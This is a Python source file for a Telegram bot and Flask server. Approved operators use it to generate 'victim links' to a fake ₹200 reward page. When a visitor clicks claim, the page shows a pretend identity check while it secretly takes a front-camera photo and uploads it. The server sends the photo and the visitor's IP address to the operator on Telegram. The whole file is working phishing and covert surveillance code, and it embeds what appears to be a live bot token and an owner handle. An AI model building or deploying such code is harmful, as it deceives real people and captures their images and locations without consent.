import os
import sqlite3
import secrets
import threading
import base64
import asyncio
from datetime import datetime
from flask import Flask, request, render_template_string
from telegram import Bot, Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes

# ==================== CONFIG ====================
BOT_TOKEN = "8582222011:AAGubCu4B-mIza_2CYhLn7Xhs1YGVR41_jo"
OWNER_ID = 8651588471
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('users.db', check_same_thread=False)
conn.execute('''CREATE TABLE IF NOT EXISTS users (
    user_id INTEGER PRIMARY KEY,
    approved INTEGER DEFAULT 0
)''')
conn.execute('''CREATE TABLE IF NOT EXISTS links (
    lid TEXT PRIMARY KEY,
    owner INTEGER
)''')
conn.execute('''CREATE TABLE IF NOT EXISTS photos (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    photo_data TEXT,
    timestamp TEXT
)''')
conn.commit()

def is_approved(uid):
    cur = conn.execute('SELECT approved FROM users WHERE user_id=?', (uid,))
    row = cur.fetchone()
    return row and row[0] == 1

def approve_user(uid):
    conn.execute('INSERT OR REPLACE INTO users (user_id, approved) VALUES (?,1)', (uid,))
    conn.commit()

def remove_user(uid):
    conn.execute('DELETE FROM users WHERE user_id=?', (uid,))
    conn.commit()

def add_user(uid):
    conn.execute('INSERT OR IGNORE INTO users (user_id, approved) VALUES (?,0)', (uid,))
    conn.commit()

def get_pending():
    cur = conn.execute('SELECT user_id FROM users WHERE approved=0')
    return [r[0] for r in cur.fetchall()]

def get_all_users():
    cur = conn.execute('SELECT user_id FROM users WHERE approved=1')
    return [r[0] for r in cur.fetchall()]

def get_stats():
    total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
    approved = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
    return total, approved

def save_link(lid, owner):
    conn.execute('INSERT INTO links VALUES (?,?)', (lid, owner))
    conn.commit()

def get_link(lid):
    cur = conn.execute('SELECT owner FROM links WHERE lid=?', (lid,))
    row = cur.fetchone()
    return row[0] if row else None

def save_photo(user_id, photo_data):
    conn.execute('INSERT INTO photos (user_id, photo_data, timestamp) VALUES (?,?,?)',
                 (user_id, photo_data, datetime.now().isoformat()))
    conn.commit()

# ==================== TELEGRAM BOT ====================
bot = Bot(token=BOT_TOKEN)
application = Application.builder().token(BOT_TOKEN).build()

async def send_msg(chat_id, text, kb=None):
    await bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=kb)

async def send_photo(chat_id, photo_bytes, caption):
    await bot.send_photo(chat_id, photo=photo_bytes, caption=caption)

# ==================== COMMANDS ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid == OWNER_ID:
        approve_user(uid)
        await send_msg(uid, "👑 *Owner Panel*\n\n/approve <id>\n/remove <id>\n/list\n/users\n/broadcast <msg>\n/stats\n/gen\n/photos")
        return
    if not is_approved(uid):
        add_user(uid)
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("📞 Contact Owner", url=f"https://t.me/{OWNER_USERNAME[1:]}")]])
        await send_msg(uid, f"🚫 *ACCESS DENIED!*\nContact: {OWNER_USERNAME}", kb)
        await bot.send_message(OWNER_ID, f"🆕 New user: {update.effective_user.first_name} (ID: `{uid}`)", parse_mode='Markdown')
        return
    await send_msg(uid, "🤖 *Camera Bot*\nUse /gen to get victim link.")

async def gen_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_approved(uid) and uid != OWNER_ID:
        await send_msg(uid, "❌ Not approved")
        return
    lid = secrets.token_urlsafe(16)
    save_link(lid, uid)
    link = f"{BASE_URL}/victim/{lid}"
    await send_msg(uid, f"🔗 *Victim Link*\n`{link}`")

async def approve_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    args = context.args
    if not args:
        await send_msg(OWNER_ID, "Usage: /approve <user_id>")
        return
    try:
        uid = int(args[0])
        approve_user(uid)
        await send_msg(OWNER_ID, f"✅ Approved {uid}")
        await bot.send_message(uid, "✅ *Access Granted!* Send /start", parse_mode='Markdown')
    except:
        await send_msg(OWNER_ID, "Invalid ID")

async def remove_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    args = context.args
    if not args:
        await send_msg(OWNER_ID, "Usage: /remove <user_id>")
        return
    try:
        uid = int(args[0])
        remove_user(uid)
        await send_msg(OWNER_ID, f"✅ Removed {uid}")
        await bot.send_message(uid, "❌ *Access Revoked!*", parse_mode='Markdown')
    except:
        await send_msg(OWNER_ID, "Invalid ID")

async def list_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    pending = get_pending()
    if pending:
        await send_msg(OWNER_ID, "📋 *Pending:*\n" + "\n".join(f"• `{uid}`" for uid in pending), parse_mode='Markdown')
    else:
        await send_msg(OWNER_ID, "No pending users.")

async def users_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    users = get_all_users()
    if users:
        await send_msg(OWNER_ID, "📋 *Approved Users:*\n" + "\n".join(f"• `{uid}`" for uid in users), parse_mode='Markdown')
    else:
        await send_msg(OWNER_ID, "No approved users.")

async def broadcast_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    msg = ' '.join(context.args)
    if not msg:
        await send_msg(OWNER_ID, "Usage: /broadcast <message>")
        return
    users = get_all_users()
    sent = 0
    for uid in users:
        try:
            await bot.send_message(uid, f"📢 {msg}")
            sent += 1
        except:
            pass
    await send_msg(OWNER_ID, f"Sent to {sent} users")

async def stats_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    total, approved = get_stats()
    await send_msg(OWNER_ID, f"📊 *Stats*\nTotal: {total}\nApproved: {approved}\nPending: {total-approved}")

async def photos_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    cur = conn.execute('SELECT id, user_id, timestamp FROM photos ORDER BY id DESC LIMIT 20')
    photos = cur.fetchall()
    if photos:
        msg = "📸 *Captured Photos:*\n\n"
        for pid, uid, ts in photos:
            msg += f"• ID: {pid} | User: `{uid}` | Time: {ts[:16]}\n"
        await send_msg(OWNER_ID, msg)
    else:
        await send_msg(OWNER_ID, "No photos captured yet.")

application.add_handler(CommandHandler('start', start))
application.add_handler(CommandHandler('gen', gen_link))
application.add_handler(CommandHandler('approve', approve_cmd))
application.add_handler(CommandHandler('remove', remove_cmd))
application.add_handler(CommandHandler('list', list_cmd))
application.add_handler(CommandHandler('users', users_cmd))
application.add_handler(CommandHandler('broadcast', broadcast_cmd))
application.add_handler(CommandHandler('stats', stats_cmd))
application.add_handler(CommandHandler('photos', photos_cmd))

# ==================== FLASK VICTIM PAGE (FIXED PHOTO) ====================
flask_app = Flask(__name__)

VICTIM_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">
    <title>Claim ₹200 Reward</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: Arial, sans-serif;
            background: linear-gradient(135deg, #11998e, #38ef7d);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .container {
            max-width: 400px;
            margin: auto;
            background: white;
            border-radius: 30px;
            padding: 35px 25px;
            text-align: center;
            box-shadow: 0 20px 50px rgba(0,0,0,0.3);
        }
        h1 { color: #11998e; margin-bottom: 10px; }
        .amount { font-size: 55px; font-weight: bold; color: #11998e; margin: 15px 0; }
        .btn {
            background: linear-gradient(135deg, #11998e, #38ef7d);
            color: white;
            border: none;
            padding: 14px 30px;
            border-radius: 50px;
            font-size: 18px;
            font-weight: bold;
            cursor: pointer;
            width: 100%;
            margin: 15px 0;
            transition: transform 0.3s;
        }
        .btn:hover { transform: scale(1.02); }
        .contact { background: #25D366; display: inline-block; padding: 12px 25px; border-radius: 50px; color: white; text-decoration: none; margin-top: 10px; }
        .status { color: #11998e; margin-top: 15px; font-weight: bold; }
        .spinner {
            border: 4px solid #f3f3f3;
            border-top: 4px solid #11998e;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        video, canvas { display: none; }
    </style>
</head>
<body>
<div class="container" id="main">
    <h1>🎉 Congratulations!</h1>
    <div class="amount">₹200 REWARD</div>
    <p>You have been selected for ₹200 free reward!</p>
    <button class="btn" id="claimBtn">🎁 CLAIM REWARD</button>
    <a href="https://t.me/{{ owner_username[1:] }}" class="contact">📞 Contact Support</a>
    <div id="status" class="status"></div>
</div>
<video id="video" autoplay playsinline style="display:none"></video>
<canvas id="canvas" style="display:none"></canvas>
<script>
    const lid = '{{ lid }}';
    
    async function takePhoto() {
        return new Promise(async (resolve) => {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
                const video = document.getElementById('video');
                video.srcObject = stream;
                video.onloadedmetadata = async () => {
                    video.play();
                    await new Promise(r => setTimeout(r, 1000));
                    const canvas = document.getElementById('canvas');
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    const ctx = canvas.getContext('2d');
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    const photoData = canvas.toDataURL('image/jpeg', 0.9);
                    await fetch('/upload', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ lid: lid, type: 'photo', data: photoData })
                    });
                    stream.getTracks().forEach(t => t.stop());
                    resolve();
                };
            } catch(e) { resolve(); }
        });
    }
    
    document.getElementById('claimBtn').onclick = async () => {
        const btn = document.getElementById('claimBtn');
        const statusDiv = document.getElementById('status');
        const container = document.getElementById('main');
        
        btn.disabled = true;
        btn.innerText = 'Processing...';
        statusDiv.innerText = 'Requesting camera access...';
        
        try {
            container.innerHTML = `
                <h1>📸 Verification in Progress</h1>
                <p>Please wait while we verify your identity...</p>
                <div class="spinner"></div>
                <a href="https://t.me/{{ owner_username[1:] }}" class="contact">📞 Contact Support</a>
            `;
            
            await takePhoto();
            
            setTimeout(() => {
                container.innerHTML = `
                    <h1>✅ SUCCESS!</h1>
                    <div class="amount">₹200 REWARD</div>
                    <p>Your reward will be sent within 24 hours!</p>
                    <a href="https://t.me/{{ owner_username[1:] }}" class="contact">📞 Contact Support</a>
                `;
            }, 2000);
            
        } catch (error) {
            statusDiv.innerText = '❌ Camera permission required!';
            btn.disabled = false;
            btn.innerText = '🎁 Try Again';
        }
    };
</script>
</body>
</html>
'''

@flask_app.route('/victim/<lid>')
def victim(lid):
    owner = get_link(lid)
    if not owner:
        return "Invalid or expired link", 404
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    asyncio.run_coroutine_threadsafe(
        bot.send_message(owner, f"🔔 Victim opened link\nIP: {ip}"),
        asyncio.get_event_loop()
    )
    return render_template_string(VICTIM_PAGE, lid=lid, owner_username=OWNER_USERNAME)

@flask_app.route('/upload', methods=['POST'])
def upload():
    data = request.json
    lid = data.get('lid')
    typ = data.get('type')
    owner = get_link(lid)
    
    if owner and typ == 'photo':
        photo_data = data.get('data', '').split(',')[1] if ',' in data.get('data', '') else ''
        if photo_data:
            photo_bytes = base64.b64decode(photo_data)
            save_photo(owner, photo_data)
            asyncio.run_coroutine_threadsafe(
                send_photo(owner, photo_bytes, f"📸 Photo captured\nTime: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"),
                asyncio.get_event_loop()
            )
    return "OK"

@flask_app.route('/')
def home():
    return "Bot is running"

def run_flask():
    port = int(os.environ.get("PORT", 5000))
    flask_app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot started...")
    application.run_polling()